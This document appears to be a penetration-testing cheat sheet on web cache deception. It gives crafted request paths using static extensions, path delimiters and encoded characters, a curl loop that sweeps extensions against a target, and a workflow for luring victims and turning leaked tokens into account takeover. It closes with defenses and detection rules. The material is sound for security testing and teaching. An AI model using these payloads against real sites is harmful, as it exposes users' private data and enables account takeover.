---
title: "Web Cache Deception Cheat Sheet: Paths and Cache Rule Testing"
description: >-
  Web cache deception tests for static extensions, path delimiters and cache rules that expose personalized responses through shared caching.
icon: eye-slash
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Cache Deception

## Cache Deception — Cheat Sheet

{% hint style="info" %}
**What is Cache Deception?**

Web cache deception occurs when a cache treats a URL as public static content while the application returns a personalized response. A second session receiving the first session's private data from that cache demonstrates the boundary failure.
{% endhint %}

<details open>

<summary>Static-Extension Abuse</summary>

{% code title="Origin maps the path loosely; cache keys on extension" overflow="wrap" %}
```http
GET /my-account/foo.css HTTP/1.1
```
{% endcode %}

{% code title="API returns identical body for any path suffix" overflow="wrap" %}
```http
GET /api/users/self/profile.js HTTP/1.1
```
{% endcode %}

{% code title="Image/font extensions = widest default cache match" overflow="wrap" %}
```http
GET /account/settings.jpg HTTP/1.1
```
{% endcode %}

{% code title="Cache reads last extension, origin reads first" overflow="wrap" %}
```http
GET /account/avatar.css.jpg HTTP/1.1
```
{% endcode %}

{% code title="Router strips dot-file, cache keeps extension" overflow="wrap" %}
```http
GET /account/.css HTTP/1.1
```
{% endcode %}

{% code title="Cache trusts the static prefix, not the final route" overflow="wrap" %}
```http
GET /robots.txt/../my-account HTTP/1.1
```
{% endcode %}

</details>

<details open>

<summary>Path-Parameter &amp; Delimiter Confusion</summary>

{% code title="Spring/Tomcat/.NET strip matrix params; cache does not" overflow="wrap" %}
```http
GET /my-account;foo.css HTTP/1.1
```
{% endcode %}

{% code title="Encoded delimiter decodes at one layer only" overflow="wrap" %}
```http
GET /my-account%3Bfoo.css HTTP/1.1
```
{% endcode %}

{% code title="Origin decodes #, truncates; cache keeps literal" overflow="wrap" %}
```http
GET /my-account%23foo.css HTTP/1.1
```
{% endcode %}

{% code title="Origin treats %3F as query start" overflow="wrap" %}
```http
GET /my-account%3Ffoo.css HTTP/1.1
```
{% endcode %}

{% code title="Slash-decoding mismatch between cache and origin" overflow="wrap" %}
```http
GET /my-account%2ffoo.css HTTP/1.1
```
{% endcode %}

{% code title="Control-character truncation discrepancy" overflow="wrap" %}
```http
GET /my-account%00.css HTTP/1.1 / /my-account%0a.css
```
{% endcode %}

{% code title="Cache collapses traversal into a static dir" overflow="wrap" %}
```http
GET /my-account/%2e%2e/static/foo.css HTTP/1.1
```
{% endcode %}

</details>

<details open>

<summary>Discovery &amp; Cache-Rule Probing</summary>

{% code title="Authorized-testing safety: isolate your own key" overflow="wrap" %}
```http
GET /my-account/cb-uniq1234.css HTTP/1.1
```
{% endcode %}

{% code title="Confirm caching: send the same request twice" overflow="wrap" %}
```http
X-Cache: HIT  |  CF-Cache-Status: HIT  |  Age: 42
```
{% endcode %}

{% code title="Origin-fetch baseline before reasoning about cache" overflow="wrap" %}
```text
Cache-Control: no-store / Pragma: no-cache
```
{% endcode %}

{% code title="Authenticated store, unauthenticated read = confirmed" overflow="wrap" %}
```http
GET /my-account/foo.css HTTP/1.1
Cookie: session=VICTIM
```
{% endcode %}

{% code title="Reverse-engineer the rule set from real assets" overflow="wrap" %}
```http
GET /static/legit.css HTTP/1.1  →  inspect Cache-Control / s-maxage
```
{% endcode %}

{% code title="Extension sweep — find the one rule that matches" overflow="wrap" %}
```bash
for e in css js png ico svg woff2 json txt pdf; do curl -s -o /dev/null -w "%{http_code} $e\n" "https://target/my-account/x.$e"; done
```
{% endcode %}

</details>

<details open>

<summary>Exploitation Workflow</summary>

{% code title="Step 1 — locate sensitive dynamic responses" overflow="wrap" %}
```text
1. Find a dynamic, authenticated, per-user page (/my-account, /api/me, /settings, dashboards, reset/verify links).
```
{% endcode %}

{% code title="Step 2 — confirm origin path-mapping tolerance" overflow="wrap" %}
```text
2. Append/confuse with a static suffix and prove origin still serves the dynamic body.
```
{% endcode %}

{% code title="Step 3 — verify the personal page got cached" overflow="wrap" %}
```text
3. Confirm the response is stored: same request twice, watch MISS→HIT and rising Age.
```
{% endcode %}

{% code title="Step 4 — unauthenticated retrieval = impact" overflow="wrap" %}
```text
4. Read it back with NO authentication and capture the leaked data.
```
{% endcode %}

{% code title="Step 5 — victim-triggered caching, attacker retrieval" overflow="wrap" %}
```text
5. Deliver: lure the victim to /victim-page/<random>.css, then race the cache TTL.
```
{% endcode %}

{% code title="Step 6 — token leak → account takeover" overflow="wrap" %}
```text
6. Escalate: chain a leaked CSRF/session/reset token into account takeover.
```
{% endcode %}

</details>

<details open>

<summary>Cache &amp; Stack Behavior Notes</summary>

{% code title="Default extension list overrides private directives" overflow="wrap" %}
```text
Cloudflare: caches by extension regardless of Cache-Control (default static-asset list).
```
{% endcode %}

{% code title="Rule-based caching + delimiter divergence" overflow="wrap" %}
```text
Akamai: caches by path/extension via rules; ;matrix and %2f handling differ from origin.
```
{% endcode %}

{% code title="Java matrix-param stripping is a built-in vector" overflow="wrap" %}
```http
Origin: Spring/Tomcat strip ;jsessionid and matrix params → /my-account;foo.css = /my-account.
```
{% endcode %}

{% code title="Loose trailing-segment routing at origin" overflow="wrap" %}
```http
Origin: many frameworks ignore trailing path segments → /my-account/foo.css = /my-account.
```
{% endcode %}

{% code title="Missing Vary: Cookie = shared private content" overflow="wrap" %}
```text
Vary header: a narrow/absent Vary widens the deception blast radius.
```
{% endcode %}

{% code title="Static-asset TTLs are long — high impact window" overflow="wrap" %}
```text
TTL & purge: short s-maxage shrinks the window; check Age vs s-maxage.
```
{% endcode %}

</details>

<details open>

<summary>Defenses &amp; Detection</summary>

{% code title="Necessary but not always sufficient on its own" overflow="wrap" %}
```text
Cache-Control: no-store, private  on every authenticated/dynamic response.
```
{% endcode %}

{% code title="Content-type validation defeats suffix tricks" overflow="wrap" %}
```text
Configure the CDN to cache ONLY by content-type / explicit allowlist, not by extension.
```
{% endcode %}

{% code title="Eliminate the parser discrepancy entirely" overflow="wrap" %}
```text
Make cache and origin agree on URL normalization (slash, semicolon, dot, %xx).
```
{% endcode %}

{% code title="Extension/content-type mismatch = do-not-cache" overflow="wrap" %}
```text
Reject requests where the extension's content-type ≠ the response content-type.
```
{% endcode %}

{% code title="Blue-team signal: cached auth-prefixed paths" overflow="wrap" %}
```text
Detection: alert on cache HITs for paths under authenticated route prefixes.
```
{% endcode %}

{% code title="Single canonicalization point at the edge" overflow="wrap" %}
```text
Strip/normalize trailing path segments and matrix params at the edge before routing.
```
{% endcode %}

</details>
